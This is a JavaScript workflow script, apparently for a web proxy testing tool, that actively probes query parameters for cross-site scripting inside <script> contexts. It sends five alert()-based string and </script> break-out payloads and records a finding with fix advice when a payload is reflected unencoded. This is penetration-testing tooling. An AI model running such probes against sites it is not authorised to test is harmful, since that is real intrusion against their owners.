/**
 * ============================================================================
 *  ACTIVE WORKFLOW — XSS Variant: JavaScript / <script> Context
 * ============================================================================
 *  WHAT IT DOES
 *    Tests reflection that lands INSIDE a <script> block or an inline JS string
 *    (var x = "REFLECTED"). Injects string break-outs and </script> break-outs
 *    and reports which executes.
 *
 *  VARIANT FOCUS: JS string break  ( ';alert()//  "-alert()-"  </script> )
 *
 *  HOW TO RUN  (ACTIVE — right-click a request)
 * ============================================================================
 */
export async function run({ request }, sdk) {
  if (!request) { sdk.console.log("no request"); return; }
  const rid = Math.random().toString(36).slice(2, 8);
  const mark = "js" + rid;
  const payloads = [
    `${mark}';alert(${rid});//`,
    `${mark}";alert(${rid});//`,
    `${mark}'-alert(${rid})-'`,
    `${mark}\\';alert(${rid});//`,
    `${mark}</script><script>alert(${rid})</script>`,
  ];
  const bodyStr = (b) => { try { if (b && b.toText) return b.toText(); if (b && b.toRaw) return sdk.asString(b.toRaw()); return b ? sdk.asString(b) : ""; } catch (e) { return ""; } };
  const params = (request.getQuery() || "").split("&").filter(Boolean).map((p) => p.split("=")[0]);
  if (!params.length) { sdk.console.log("Script XSS: no query params."); return; }
  const send = async (name, pl) => {
    const spec = request.toSpec();
    const parts = (request.getQuery() || "").split("&").filter(Boolean);
    let done = false;
    const q = parts.map((p) => { const n = p.split("=")[0]; if (n === name) { done = true; return n + "=" + encodeURIComponent(pl); } return p; });
    if (!done) q.push(name + "=" + encodeURIComponent(pl));
    try { spec.setQuery(q.join("&")); } catch (e) { try { spec.setPath(request.getPath() + "?" + q.join("&")); } catch (e2) {} }
    return sdk.requests.send(spec);
  };
  let hit = false;
  for (const name of params) for (const pl of payloads) {
    let res; try { res = await send(name, pl); } catch (e) { continue; }
    const body = bodyStr(res.response.getBody());
    if (!body) continue;
    const i = body.indexOf(pl);
    if (i === -1) continue;
    // Only meaningful if the reflection is within a <script> region.
    const before = body.slice(0, i);
    const inScript = /<script[^>]*>(?:(?!<\/script>)[\s\S])*$/i.test(before);
    if (inScript) {
      hit = true;
      sdk.console.log(`[XSS/script] param "${name}" breaks JS string: ${pl}`);
      await sdk.findings.create({ title: `XSS (script context) — "${name}"`, description: `Parameter "${name}" on ${request.getMethod()} ${request.getPath()} (${request.getHost()}) reflects un-encoded inside a <script> block:\n  ${pl}\nLikely JS execution. Fix: never place untrusted data in a JS context; JSON-encode + CSP. See payloads/xss/.`, reporter: "Active: XSS Script Context", request: res.request });
      break;
    }
  }
  if (!hit) sdk.console.log("Script XSS: no <script>-context break found.");
}
